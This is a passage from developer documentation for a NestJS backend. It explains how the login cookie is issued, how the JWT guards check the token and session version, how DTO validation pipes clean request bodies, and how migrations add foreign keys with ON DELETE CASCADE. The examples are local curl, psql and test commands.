     maxAge: COOKIE_MAX_AGE,
   });
   return body;
   ```
6. Express turns `response.cookie(...)` into a `Set-Cookie` header. The body that goes back is `{ requiresTwoFactor, user }`, with no token in it.
7. The browser keeps the cookie. From now on, it adds `Cookie: access_token=...` to every request by itself.

In short: **AuthService makes the token, AuthController gives the cookie, the browser keeps it, and the guard checks it.**

Why the work is split in two:

- **The service** holds the logic: the password, the token. It knows nothing about HTTP.
- **The controller** handles HTTP: the request, the answer and its headers. A cookie is part of HTTP, so it belongs here.

Why the token is taken out of the body: if the frontend received it, it would have to keep it somewhere JavaScript can read (see 4.3). In an HttpOnly cookie, no script can reach it.

#### Which routes give the cookie

All five call `startSession()`:

| Route | When |
|---|---|
| `POST /auth/register/finish` | The end of sign-up (see 3.8). |
| `POST /auth/login` | Email and password, when 2FA is off. |
| `POST /auth/google/login` | The Google button, when 2FA is off. |
| `POST /auth/2fa/totp/login/verify` | The 6-digit code, when 2FA is on. |
| `PATCH /auth/password` | A password change. |

Why a password change gives a **new** cookie: it raises `sessionVersion`, so the old cookie stops working everywhere. The new cookie, with the new version, keeps the user logged in on this device only. Other devices are logged out.

Two cases give **no** cookie:

- **Login with 2FA on.** `AuthService` returns a challenge (`requiresTwoFactor: true` and a `challengeToken`), not a token. `startSession()` sees there is no `accessToken`, and returns the answer unchanged. The cookie comes only after the code is checked.
- **Password reset** (`POST /auth/password/reset`). It raises `sessionVersion`, so every old cookie stops working, and the user logs in again.

Who **removes** the cookie:

- `POST /auth/logout`, with `response.clearCookie('access_token', COOKIE_OPTIONS)`.
- The browser itself, after 7 days (`maxAge`).

#### Example: watch the cookie being given

With your own account:

```bash
curl -sk -i -X POST https://localhost:8443/api/auth/login \
  -H 'Content-Type: application/json' \
  -d '{"email":"you@gmail.com","password":"Test1234!"}'
```

`-i` also prints the headers of the answer. Among them you see:

```
Set-Cookie: access_token=eyJhbGci...; Max-Age=604800; Path=/; Expires=...; HttpOnly; Secure; SameSite=Lax
```

The body at the end has `user`, but no token. With a wrong password, or with 2FA on, there is no `Set-Cookie` line.

### 5.2 What a guard is

#### The simple picture

Think of the backend as a building, and of each route as a room.

- Some rooms are **open**: anyone can walk in, like the list of listings.
- Some rooms are **private**: your settings, your messages.

In front of each private room stands a **guard**. The guard does not do the room's work. It only decides one thing: **come in, or go away**.

- **The badge** is the `access_token` cookie. The backend gives it at login (see 5.1), and the browser shows it by itself at every door.
- **The sign on the door** is `@UseGuards(JwtAuthGuard)`, written above a route. No sign means an open door.

![Rooms, a badge and guards](diagrams/guard-doors.svg)

Login and sign-up have no sign, on purpose: you cannot have a badge before you log in.

#### Example: follow one click

You open the Settings page:

1. The browser sends `GET /api/auth/security`, with the cookie.
2. nginx passes it to the backend.
3. `cookieParser` reads the cookie text into `request.cookies`.
4. NestJS sees `@UseGuards(JwtAuthGuard)` above the route, so it calls the guard first.
5. The guard asks its 4 questions (see 5.4). All answers are yes.
6. The controller runs and sends back **your** settings.

With no cookie, or a fake one, step 5 says no: the answer is `401`, and step 6 never happens.

#### In NestJS words

A guard answers one question: **may this request go on?**

- It returns `true`: the request goes on to the pipes, then to the controller.
- It throws an error: the request stops with `401`. The controller never runs.

In the line of steps (see 2.1), the guard runs **after the middleware**, so `cookieParser` has already filled `request.cookies`. It runs **before the pipes**, so a stranger's request is refused before its body is even checked.

NestJS gives the rule: a guard is a class with one method, `canActivate(context)`. Ours says so with `implements CanActivate`.

### 5.3 Our two guards

Both are in one file, `backend/src/auth/jwt-auth.guard.ts`, and both are ours:

| Guard | When the token is missing or wrong | Used on |
|---|---|---|
| `JwtAuthGuard` | Stops the request with `401`. | Every protected route. |
| `OptionalJwtAuthGuard` | Lets the request go on, as "nobody". | `GET /auth/me` only. |

There is no global guard in the project (no `APP_GUARD`). A route is **public** unless it says `@UseGuards(...)`.

### 5.4 `JwtAuthGuard`, step by step

![The steps of JwtAuthGuard](diagrams/jwt-auth-guard.svg)

```ts
async canActivate(context: ExecutionContext): Promise<boolean> {
  const request = context.switchToHttp().getRequest<AuthenticatedRequest>();
  const token: unknown = request.cookies?.access_token;                    // 1

  if (typeof token !== 'string' || !token) {
    throw new UnauthorizedException('Authentication token is missing');
  }

  try {
    const payload = await this.jwtService.verifyAsync<JwtPayload>(token);  // 2

    if (!Number.isSafeInteger(payload.sub) || payload.sub <= 0) {          // 3
      throw new Error('Invalid user ID in token');
    }

    const user = await this.dataSource.getRepository(User).findOne({       // 4
      where: { id: payload.sub },
      select: { id: true, sessionVersion: true },
    });

    if (!user || (payload.sessionVersion ?? 0) !== user.sessionVersion) {
      throw new Error('Session is no longer valid');
    }

    request.user = { ...payload, userId: payload.sub };                     // 5
    return true;
  } catch {
    throw new UnauthorizedException('Invalid or expired token');
  }
}
```

1. **Read the cookie.** If `access_token` is missing, or is not a non-empty string, the answer is `401 "Authentication token is missing"`. The type check is there because `cookie-parser` can turn a cookie value into an object.
2. **Check the signature and the expiry.** `verifyAsync` throws if the token was not signed with our `JWT_SECRET`, or if `exp` has passed.
3. **Check the user ID.** `sub` must be a positive whole number.
4. **Check the database.** The user must exist, and its `sessionVersion` must equal the one in the token. Only two columns are loaded, to keep the query small.
5. **Save the result.** `request.user` now holds the user ID, and the request goes on.

Steps 2 to 4 are inside one `try ... catch`, so every failure gives the same answer: `401 "Invalid or expired token"`. This is on purpose: an attacker cannot learn which check failed.

### 5.5 Where `sub` comes from, and why step 4 asks the database

The token holds `sub` and `sessionVersion`. Both come from the database: from your row in the `user` table.

#### The `user` table

Every user is one row. With the 4 demo users and one new account, it looks like this (password hashes shortened):

```
 id | firstName | email                     | passwordHash | sessionVersion
----+-----------+---------------------------+--------------+----------------
  1 | Hassan    | hassan.owner@irent.local  | $2b$10$...   |              0
  2 | Imane     | imane.owner@irent.local   | $2b$10$...   |              0
  3 | Youssef   | youssef.owner@irent.local | $2b$10$...   |              0
  4 | Salma     | salma.owner@irent.local   | $2b$10$...   |              0
  5 | Test      | you@gmail.com             | $2b$12$...   |              0
```

- `id` is a number the database gives each new user by itself: 1, 2, 3, and so on (`@PrimaryGeneratedColumn()` in `backend/src/auth/user.entity.ts`).
- `sessionVersion` is the password's version number. It starts at `0` (`@Column({ type: 'integer', default: 0 })`).

To see your own table:

```bash
docker exec postgres sh -c 'psql -U "$POSTGRES_USER" -d "$POSTGRES_DB" -c "SELECT id, \"firstName\", email, \"sessionVersion\" FROM \"user\" ORDER BY id;"'
```

#### Login: the row becomes the token

![Your row in the user table becomes the token](diagrams/token-from-database.svg)

1. The backend finds your row by email. In SQL, that is:
   ```sql
   SELECT * FROM "user" WHERE email = 'you@gmail.com';
   ```
   In our code, it is `findOne({ where: { email } })` in `validateCredentials()`.
2. bcrypt checks the password against `passwordHash`.
3. Two values of the row are copied into the token (`issueAuthenticatedSession()` in `auth.service.ts`):
   ```ts
   this.jwtService.signAsync({
     sub: user.id,                              // id 5  →  "sub": 5
     sessionVersion: user.sessionVersion || 0,  // 0     →  "sessionVersion": 0
   });
   ```
4. The JWT library adds `iat` and `exp` by itself.

So `sub` is just **the `id` of the row that logged in**, written under the name `sub`:

| Who logs in | Row found | The token gets |
|---|---|---|
| `hassan.owner@irent.local` | row 1 | `"sub": 1` |
| `imane.owner@irent.local` | row 2 | `"sub": 2` |
| `you@gmail.com` | row 5 | `"sub": 5` |

#### The four fields of the token

| Field | Short for | Means | Written by | Used by |
|---|---|---|---|---|
| `sub` | subject | The user ID: who the token is about. | Our code (`user.id`) | Every protected route, to know who is asking. |
| `sessionVersion` | our own name | The password's version number. | Our code (`user.sessionVersion`) | The guard, step 4. |
| `iat` | issued at | When the token was made, in seconds since 1970. | The JWT library | Nobody. It is only information. |
| `exp` | expires | When the token dies: 7 days after `iat`. | The JWT library (`expiresIn: '7d'`) | `verifyAsync`, step 2. |

`sub`, `iat` and `exp` are the standard names of every JWT, so every library understands them. `sessionVersion` is our own addition.

To read a date like `iat`:

```bash
date -u -d @1796401626
```

```
Fri Dec  4 04:27:06 PM UTC 2026
```

#### Every next request: the guard goes back to the table

The token is a **copy** made at login. The row can change later, but the copy never does. So on every protected request, step 4 of the guard loads the same row again, and compares:

```sql
SELECT id, "sessionVersion" FROM "user" WHERE id = 5;
```

![The guard compares the token with the row](diagrams/guard-database-check.svg)

#### Example 1: nothing changed

```
 token says:      sub 5, sessionVersion 0
 database says:   id  5, sessionVersion 0     ← the row exists, same number: allowed
```

This is every normal request of a logged-in user.

#### Example 2: a password change, a laptop and a phone

1. **Monday.** You log in on your laptop and on your phone. Both tokens say `sessionVersion: 0`, and row 5 says `0`. Both work.
2. **Tuesday.** You change your password on the laptop. Row 5 changes:
   ```
    BEFORE                       AFTER
    id | sessionVersion          id | sessionVersion
   ----+----------------        ----+----------------
     5 |              0           5 |              1   ← +1
   ```
   The laptop gets a new cookie, with `1` inside (see 5.1).
3. **The phone** still sends its old token:
   ```
    old token says:  sub 5, sessionVersion 0
    database says:   id  5, sessionVersion 1     ← different: 401, refused
   ```
   The phone is logged out.
4. **The laptop** sends its new token: `1` equals `1`, so it stays logged in.

The same happens to a stolen cookie: changing the password makes the stolen copy useless right away.

#### Example 3: the user is deleted

```
 id | sessionVersion
----+----------------
(0 rows)                                      ← no user: 401, refused
```

#### Why this check is needed

On its own, a JWT cannot be cancelled: it stays valid until `exp`, 7 days later. This check adds two ways to stop it early:

| Event | What changes in the row | Result for an old token |
|---|---|---|
| The password is changed or reset | `sessionVersion` goes up by one | The versions differ: refused |
| The user is deleted | The row is gone | No user found: refused |

The cost is one small query per protected request, and it loads only 2 columns.

#### In one picture

```
   LOGIN                                     EVERY NEXT REQUEST
   ─────                                     ──────────────────
   find the row by email                     read the token: sub 5, version 0
          │                                             │
          ▼                                             ▼
   row 5: id 5, version 0  ── copy ──►  token     load row 5 again
                                                        │
                                         same version?  yes ► allowed
                                                        no  ► 401
```

### 5.6 Where the guard is attached

`@UseGuards(JwtAuthGuard)` can be put in two places:

- **On the controller class:** every route in it is protected.
- **On one method:** only that route is protected. The others stay public.

#### Example: `listings.controller.ts`

```ts
@Get()                       // GET /listings: public, anyone can browse
...
@Get('mine')
@UseGuards(JwtAuthGuard)     // GET /listings/mine: needs a login
```

In the whole project:

| Controller | Where the guard is | What is protected |
|---|---|---|
| `chat`, `friends`, `profile`, `users`, `analytics`, `handshake` | On the class | All their routes |
| `auth` | On 10 methods | 9 with `JwtAuthGuard` (security, password, 2FA, Google link, email change), 1 with `OptionalJwtAuthGuard` (`me`) |
| `listings` | On 4 methods | `mine`, create, upload and delete. `GET /listings` stays public. |
| `reviews` | On 3 methods | All three: read, can-review and create. |
| `roommates` | On 1 method | Creating a post. The list stays public. |

The other `auth` routes (sign-up, login, password reset) are public on purpose: a user who is not logged in yet must be able to use them.

### 5.7 How the controller gets the user

The guard saves the user in `request.user`. A controller reads it in one of two ways.

With the `@CurrentUserId()` decorator, as in `auth.controller.ts`:

```ts
@Get('security')
@UseGuards(JwtAuthGuard)
getSecuritySettings(@CurrentUserId() userId: number) {
  return this.authService.getSecuritySettings(userId);
}
```

The decorator (`backend/src/handshake/decorators/current-user-id.decorator.ts`) reads `request.user.sub`, and throws `401` if it is not a valid ID.

Or with `@Req()`, as in `listings.controller.ts`:

```ts
@Get('mine')
@UseGuards(JwtAuthGuard)
findMine(@Req() request: AuthenticatedRequest) {
  return this.listingsService.findByOwner(request.user!.sub);
}
```

The `!` tells TypeScript "`user` is surely there". That is safe only because the guard ran first.

Either way, the user ID always comes from the checked token, never from the body or the URL. A user cannot pretend to be someone else by sending another ID.

### 5.8 `OptionalJwtAuthGuard`: everyone may pass

```ts
@Injectable()
export class OptionalJwtAuthGuard extends JwtAuthGuard {
  async canActivate(context: ExecutionContext): Promise<boolean> {
    try {
      return await super.canActivate(context);   // run all the normal checks
    } catch {
      const request = context.switchToHttp().getRequest<AuthenticatedRequest>();
      request.user = undefined;                  // failed: go on as "nobody"
      return true;
    }
  }
}
```

It reuses every check of `JwtAuthGuard` (`extends` and `super`), and only changes what happens on a failure.

It is used on one route: `GET /auth/me`. The frontend calls it on every page load to ask "who am I?". A visitor who is not logged in is normal, not an error:

```ts
@Get('me')
@UseGuards(OptionalJwtAuthGuard)
async getCurrentUser(@Req() request: AuthenticatedRequest) {
  if (!request.user) return null;   // nobody is logged in
  ...
}
```

With `JwtAuthGuard` here, every logged-out visitor would get a `401`, and Chrome would print a red line in the console.

### 5.9 Same missing token, three answers

Tested on the running app, with no cookie:

```bash
curl -sk https://localhost:8443/api/auth/security -w '   <- HTTP %{http_code}\n'
curl -sk https://localhost:8443/api/listings/mine -w '   <- HTTP %{http_code}\n'
curl -sk https://localhost:8443/api/auth/me       -w '   <- HTTP %{http_code}\n'
```

```
{"ok":false,"status":401,"code":"UNAUTHORIZED","message":"Authentication token is missing"}   <- HTTP 200
{"message":"Authentication token is missing","error":"Unauthorized","statusCode":401}   <- HTTP 401
   <- HTTP 200
```

1. **`/auth/security`:** `JwtAuthGuard` throws `401`. The auth controller has `ExpectedFailureFilter`, which sends it as HTTP `200` with `"ok":false` (see 3.12).
2. **`/listings/mine`:** the same guard and the same error, but the listings controller has no such filter, so it stays a real `401`.
3. **`/auth/me`:** `OptionalJwtAuthGuard` caught the error. The controller answered `null`, which arrives as an empty body.

### 5.10 Why other modules can use our guard

The guard is not listed in any `providers`. When a controller says `@UseGuards(JwtAuthGuard)`, NestJS creates the guard inside **that controller's module**. The guard needs two things:

```ts
constructor(
  private readonly jwtService: JwtService,   // from SharedJwtModule
  private readonly dataSource: DataSource,   // from TypeORM, available everywhere
) {}
```

`DataSource` is always there. `JwtService` is not, so every module that uses the guard imports it:

- `listings`, `profile`, `analytics`, `friends`, `handshake` and `roommates` import `AuthModule`, which exports `SharedJwtModule`.
- `chat`, `users` and `reviews` import `SharedJwtModule` directly.

If a module forgot this import, the backend would stop at startup with "Nest can't resolve dependencies of the JwtAuthGuard".

### 5.11 The chat does not use the guard

A WebSocket connection does not go through `@UseGuards`. The chat checks the user itself, in `handleConnection` of `backend/src/chat/chat.gateway.ts`:

1. Is the origin allowed?
2. Is there an `access_token` cookie?
3. `verifyAsync(token)`: the signature and the expiry.
4. Is `sub` a valid ID?

If one check fails, the connection is closed. It does **not** do step 4 of the guard (the database), so after a password change, an old token can still open the chat until it expires.

### 5.12 Tests

`backend/src/auth/jwt-auth.guard.spec.ts` has 5 tests:

1. A token whose session version matches the user is accepted.
2. A token made before the version changed is refused.
3. A token without a version counts as version 0.
4. A token whose user no longer exists is refused.
5. The optional guard lets a stale session through, as "nobody".

```bash
docker exec backend npx vitest run src/auth/jwt-auth.guard.spec.ts
```

### 5.13 In one sentence

`AuthService` makes the token, `AuthController` puts it in an HttpOnly cookie, the browser sends it back with every request, and `JwtAuthGuard` checks it (the cookie, the signature, the user ID and the session version) before any protected controller runs. `OptionalJwtAuthGuard` runs the same checks, but lets everyone through.

---

## 6. Pipes and DTO validation: is the data OK?

### 6.1 The problem

Our frontend checks the sign-up form before sending it. But anyone can skip the frontend and send anything with curl or Postman:

```bash
curl -sk -X POST https://localhost:8443/api/auth/register/start \
  -H 'Content-Type: application/json' \
  -d '{"firstName":"T3st","dateOfBirth":"2015-01-01","gender":"other"}'
```

So the **backend must check every body itself**. The subject also asks for validation on both sides. This is the job of **pipes** and **DTOs**.

### 6.2 Two words: DTO and pipe

- A **DTO** (Data Transfer Object) is a class that describes **what a body must look like**. Think of a paper form with its rules printed on it.
- A **pipe** is code that runs **just before the controller**. It checks the input against the DTO, and can clean it up.

The pipe has its place in the line of steps (see 2.1), right after the guard:

```
request → middleware → GUARD → PIPE → controller
            (cookie)   (who?)  (is the data OK?)
```

The guard always answers first. Without a cookie, `GET /api/users/abc` answers `401`, not a "bad number" error:

```
{"message":"Authentication token is missing","error":"Unauthorized","statusCode":401}
```

### 6.3 The DTO: a form with rules

`backend/src/auth/dto/start-registration.dto.ts`:

```ts
export class StartRegistrationDto {
  @IsPersonName()          // the rule for firstName
  firstName: string;

  @IsPersonName()          // the rule for lastName
  lastName: string;

  @IsAdultBirthDate()      // the rule for dateOfBirth
  dateOfBirth: string;

  @IsIn(['male', 'female'])
  gender: string;

  // Sent only when the user signs up with Google.
  @IsOptional()
  @IsString()
  @IsNotEmpty()
  credential?: string;
}
```

Each `@Something()` above a field is **one rule** for that field. The class runs no code by itself: it only describes. The rules come from the `class-validator` library, or are ours (see 6.6).

### 6.4 One line turns the pipe on

`backend/src/main.ts`:

```ts
app.useGlobalPipes(new ValidationPipe({ transform: true, whitelist: true }));
```

| Part | Meaning |
|---|---|
| `useGlobalPipes` | The pipe runs for **every** route of the backend. |
| `ValidationPipe` | Ready-made by NestJS. It uses `class-transformer` and `class-validator`. |
| `transform: true` | The controller receives a real DTO object, with cleaned values (for example, trimmed names). |
| `whitelist: true` | Fields that have no rule in the DTO are **removed**. |

**How does the pipe know which DTO to use?** It reads the type written in the controller:

```ts
@Post('register/start')
startRegistration(@Body() data: StartRegistrationDto) {   // ← this type
  return this.authService.startRegistration(data);
}
```

### 6.5 What happens, step by step

![What ValidationPipe does to a body](diagrams/validation-pipe.svg)

1. **Transform.** The pipe builds a `StartRegistrationDto` object from the JSON, and runs the `@Transform` rules. The name `"  T3st  "` becomes `"T3st"`.
2. **Validate.** It checks every rule of every field, and collects **all** the errors, not only the first one.
3. **Whitelist.** It removes the fields that have no rule.
4. **The result:**
   - **Errors:** it throws one `400` with the list of messages. The controller never runs.
   - **No errors:** the controller receives the clean object.

#### Example 1: several mistakes at once

```json
{ "firstName": "  T3st  ", "lastName": "", "dateOfBirth": "2015-01-01", "gender": "other" }
```

The pipe finds 4 errors:

```
firstName:   First and last name must contain only letters
lastName:    lastName should not be empty
dateOfBirth: You must be at least 18 years old
gender:      gender must be one of the following values: male, female
```

The real route answers with only one of them:

```json
{"ok":false,"status":400,"code":"INVALID_REQUEST","message":"First and last name must contain only letters"}
```

`ExpectedFailureFilter` (see 3.12) keeps the first message of the list:

```ts
// A validation error carries a list of messages: keep the first one.
const message = Array.isArray(details.message) ? details.message[0] : details.message;
```

#### Example 2: the trim

You send `"firstName": "  Test  "`. The controller receives `"firstName": "Test"`.

The trim is part of `IsPersonName()`:

```ts
Transform(({ value }) => typeof value === 'string' ? value.trim() : value)
```

It runs **before** the rules are checked. So a name made only of spaces, `"   "`, becomes `""`, and `IsNotEmpty` refuses it.

#### Example 3: an extra field

You send a good body, plus a field that is not in the DTO:

```json
{ "firstName": "Test", "lastName": "User", "dateOfBirth": "1999-05-20", "gender": "male", "isAdmin": true }
```

After the pipe, the controller receives:

```json
{ "firstName": "Test", "lastName": "User", "dateOfBirth": "1999-05-20", "gender": "male" }
```

`isAdmin` is gone, without any error. This is a safety net: even if some code copied the whole body into the database, nobody could slip in a field like `isAdmin` or `sessionVersion`.

### 6.6 Our own rules, written once

Some rules don't exist in `class-validator`, like "letters only" or "18 or older". We wrote them, and packed each set of rules under one name:

![Our own validation rules](diagrams/custom-rules.svg)

Two NestJS and `class-validator` tools make this possible:

- **`registerDecorator()`** creates a **new rule**. For example, `IsOldEnough` in `auth/birth-date-rules.ts`:
  ```ts
  registerDecorator({
    name: 'isOldEnough',
    target: target.constructor,
    propertyName: String(propertyName),
    options: { message: `You must be at least ${MINIMUM_AGE} years old` },
    validator: {
      validate(value: unknown) {
        if (typeof value !== 'string' || isNaN(new Date(value).getTime())) {
          return true;   // not a date: the date rules report it, not this one
        }
        return isOldEnough(value);
      },
    },
  });
  ```
  `validate()` returns `true` (OK) or `false` (show the message). Each rule reports only its own problem: a bad date is left to `IsDateString`.

- **`applyDecorators()`** **packs** several rules under one name. For example, `auth/password-rules.ts`:
  ```ts
  export function IsValidPassword(): PropertyDecorator {
    return applyDecorators(
      IsString(),
      MinLength(8),
      MaxLength(64),
      Matches(/[a-z]/, { message: 'Password must contain a lowercase letter' }),
      Matches(/[A-Z]/, { message: 'Password must contain an uppercase letter' }),
      Matches(/[0-9]/, { message: 'Password must contain a number' }),
      Matches(/[^a-zA-Z0-9\s]/, { message: 'Password must contain a special character' }),
    );
  }
  ```

The rules are written once and used in several DTOs:

| Rule | Used in |
|---|---|
| `IsPersonName()` | sign-up, profile update |
| `IsAdultBirthDate()` | sign-up |
| `IsValidPassword()` | sign-up, change password, reset password |

Change the password rule in one file, and all three routes follow.

### 6.7 An optional field: the Google `credential`

`credential` is the **Google token**. It is sent only when someone signs up with the **Google button**. A normal sign-up (name, email, code) does not send it, so the field is **optional**.

```ts
@IsOptional()        // 1. if the field is missing, skip the rules below
@IsString()          // 2. if it is there, it must be text
@IsNotEmpty()        // 3. if it is there, it cannot be ""
credential?: string; // 4. for TypeScript: this field may not exist
```

1. **`@IsOptional()`** is a switch for the other rules. If `credential` is missing, or `null`, the pipe **skips** `IsString` and `IsNotEmpty` for this field. If it is there, the pipe checks them.
2. **`@IsString()`**: if it is there, it must be text, not a number or an object.
3. **`@IsNotEmpty()`**: if it is there, it cannot be the empty string `""`.
4. **`credential?: string`**: the `?` tells TypeScript "this field may not exist". It is only for the editor and the compiler. It checks **nothing** when the app runs. The decorators do the checking.

**A simple picture:** a paper form with a box "Google token, only if you used Google". If the box is blank, the clerk skips it. If something is written in it, the clerk checks that it is text and not empty.

![The optional Google credential](diagrams/optional-credential.svg)

#### Example: six bodies, tested on the real DTO

The name, the birth date and the gender are the same each time. Only `credential` changes:

| What is sent | The pipe | Why |
|---|---|---|
| no `credential` field | passes | `IsOptional`: missing, so the rules are skipped |
| `"credential": null` | passes | `IsOptional` counts `null` as missing too |
| `"credential": ""` | **refused**: `credential should not be empty` | it is there, so `IsNotEmpty` runs |
| `"credential": 123` | **refused**: `credential must be a string` | it is there, so `IsString` runs |
| `"credential": "eyJhbGci..."` | passes | text, and not empty |
| `"credential": "   "` | passes | spaces are not "empty" for `IsNotEmpty` |

#### After the pipe: the service picks the path

`backend/src/auth/auth.service.ts`, `startRegistration()`:

```ts
if (credential) {
  const identity = await this.verifyGoogleCredential(credential);   // ask Google
  ...
  session.email = email;          // the email comes from Google
  session.googleId = identity.googleId;
  session.isVerified = true;      // no email code needed
}
```

| Path | Body | What happens |
|---|---|---|
| Normal | no `credential` | The session starts without an email. The email and the code come in steps 2 and 3 (see 3.6 and 3.7). |
| Google | `credential` with a real Google token | Google confirms the email. The session starts verified, and steps 2 and 3 are skipped. |

#### The pipe checks the shape, not the truth

The pipe can only check that the token **looks** right: text, not empty. Only Google can tell whether it is **real**. So a fake token passes the pipe, and the service refuses it:

```bash
curl -sk -X POST https://localhost:8443/api/auth/register/start \
  -H 'Content-Type: application/json' \
  -d '{"firstName":"Test","lastName":"User","dateOfBirth":"1999-05-20","gender":"male","credential":"fake-token"}'
```

```json
{"ok":false,"status":401,"code":"UNAUTHORIZED","message":"Invalid Google credential"}
```

This is also why `"   "` is safe, even though it passes the pipe: Google refuses it the same way.

### 6.8 Real answers from the app

Each line was sent to the running backend:

| What is sent | The answer |
|---|---|
| `"firstName":"T3st"` | First and last name must contain only letters |
| a first name of 26 letters | Name is too long. Maximum 20 characters. |
| `"dateOfBirth":"2015-01-01"` | You must be at least 18 years old |
| `"dateOfBirth":"20-05-1999"` | Date of birth must use YYYY-MM-DD format |
| `"gender":"other"` | gender must be one of the following values: male, female |
| `{}`, an empty body | firstName must be a string |
| `"sessionId":"abc"` | sessionId must be a UUID |
| `"code":"12ab"` | Verification code must be 6 digits |
| `"password":"abcdefgh"` | Password must contain a special character |

### 6.9 Why the password shows one rule at a time

`abcdefgh` breaks 3 rules (no uppercase letter, no number, no symbol), but only one message comes back.

The 4 password checks all use the same kind of rule, `@Matches`, and `class-validator` keeps **one message per kind of rule**. The last failing one wins:

| Password | What is missing | The message |
|---|---|---|
| `abcdefgh` | uppercase, number, symbol | special character |
| `abcdefg!` | uppercase, number | number |
| `Abcdefg!` | number | number |

This is fine in practice. The frontend (`PasswordStrength.tsx`) shows the full checklist **before** sending, so the backend message is only a safety net for someone who skips the frontend.

### 6.10 Pipes for numbers in the URL

Our `auth` and `profile` routes have no numbers in the URL, so they only need the global `ValidationPipe`. Other parts of the project also check numbers in the URL, with a pipe on the parameter:

```ts
@Get(':userId')
getProfile(@Param('userId', ParseIntPipe) userId: number) { ... }
```

- `ParseIntPipe`, ready-made by NestJS, turns the text `"7"` into the number `7`, and refuses `"abc"` with `400`.
- `IdPipe` (`backend/src/id.pipe.ts`) does the same, and also refuses numbers too big for a database integer (over `2147483647`).

### 6.11 In one sentence

The DTO describes what a body must look like, and the global `ValidationPipe` checks every body against it before the controller runs: it trims, checks every rule, removes unknown fields, and answers `400` if something is wrong. An optional field like `credential` is checked only when it is there.

---

## 7. Foreign keys and `ON DELETE CASCADE`

### 7.1 The problem

Some tables keep a row **for a user**. For example, when you ask to reset your password, the backend saves your code in `password_reset_token`:

| id | userId | tokenHash | expiresAt |
|---|---|---|---|
| 1 | `42` | `9f86d0…` | 12:05 |

`userId = 42` means "this code belongs to user 42". But for Postgres, without a rule, `42` is **just a number**. It does not know that this number is linked to a row in the `user` table, so it checks nothing.

### 7.2 A foreign key: "this number must be a real user"

A **foreign key** is a rule inside Postgres that links a column to another table:

```sql
FOREIGN KEY ("userId") REFERENCES "user"("id")
```

It means: **`userId` must be the `id` of a user that really exists.** If the code tries to save a reset code for user `999999` and there is no such user, Postgres refuses:

```
ERROR:  insert or update on table "password_reset_token" violates foreign key constraint "FK_password_reset_token_user"
```

### 7.3 `ON DELETE CASCADE`: delete the user, delete their rows

A foreign key also needs to know **what to do when the user is deleted**. `ON DELETE CASCADE` means:

> When the user is deleted, delete everything that belongs to them too.

"Cascade" means a **waterfall**: the delete flows down from the user to all the rows that point to them. Think of a school that removes a student: with cascade, the student's library card and locker are cancelled at the same time.

### 7.4 The three possible rules

![Deleting a user who still has a reset code: three possible rules](diagrams/on-delete-cascade.svg)

User 42 still has a reset code, and we run `DELETE FROM "user" WHERE id = 42;`:

| Rule on `userId` | The user | Their reset code |
|---|---|---|
| **`ON DELETE CASCADE`** (what we use) | deleted | **deleted too, automatically** |
| Foreign key, no rule (the default) | **not deleted**: Postgres refuses | kept |
| No foreign key (before the fix) | deleted | kept, and points to nobody (an **orphan** row) |

A reset code or an email change code only makes sense while its user exists. A code for a deleted user is useless, so deleting it with the user is the right choice.

### 7.5 Where it is in our code

The rule lives in a **migration**, because migrations are what change the database (`synchronize: false` in `app.module.ts`). It is in `backend/src/migrations/1796500000000-AuthForeignKeysAndDropSms.ts`:

```ts
// A code of a user that no longer exists would make the foreign key fail.
await queryRunner.query(`DELETE FROM "email_change_challenge" WHERE "userId" NOT IN (SELECT "id" FROM "user")`);
await queryRunner.query(`DELETE FROM "password_reset_token" WHERE "userId" NOT IN (SELECT "id" FROM "user")`);
await queryRunner.query(`ALTER TABLE "email_change_challenge" ADD CONSTRAINT "FK_email_change_challenge_user" FOREIGN KEY ("userId") REFERENCES "user"("id") ON DELETE CASCADE`);
await queryRunner.query(`ALTER TABLE "password_reset_token" ADD CONSTRAINT "FK_password_reset_token_user" FOREIGN KEY ("userId") REFERENCES "user"("id") ON DELETE CASCADE`);
```

1. **First, delete the orphan codes.** Postgres refuses to add a foreign key if one existing row already breaks it, so codes that point to a missing user are removed first. They are short-lived codes (5 minutes), so nothing useful is lost.
2. **Then add the two foreign keys**, with `ON DELETE CASCADE`.

The other auth tables already had the same rule, for example `totp_login_challenge` in `1795310000000-SecurityHardening.ts`:

```sql
ALTER TABLE "totp_login_challenge" ADD CONSTRAINT "FK_totp_login_challenge_user"
  FOREIGN KEY ("userId") REFERENCES "user"("id") ON DELETE CASCADE
```

### 7.6 Why the rule is in the migration and not in the entity

The entity (`password-reset-challenge.entity.ts`) keeps a plain `userId: number` column, like every auth table that has a foreign key. All the foreign keys of the project are written by hand in migrations.

So **do not use `migration:generate` as it is**. It compares the entities with the database, sees foreign keys that the entities do not describe, and writes `DROP CONSTRAINT` for them. Always read a generated migration before running it.

### 7.7 See it yourself

Open `psql` in the database container (the user and the database name are `DB_USERNAME` and `DB_NAME` from `.env`):

```bash
docker exec -it postgres psql -U irent_user -d irent
```

Then show the table. The foreign key is listed at the end:

```
irent=# \d password_reset_token
...
Foreign-key constraints:
    "FK_password_reset_token_user" FOREIGN KEY ("userId") REFERENCES "user"(id) ON DELETE CASCADE
```

### 7.8 In one sentence

A foreign key makes Postgres check that `userId` is a real user, and `ON DELETE CASCADE` makes it delete the user's codes when the user is deleted, so no row can ever point to a user who does not exist.
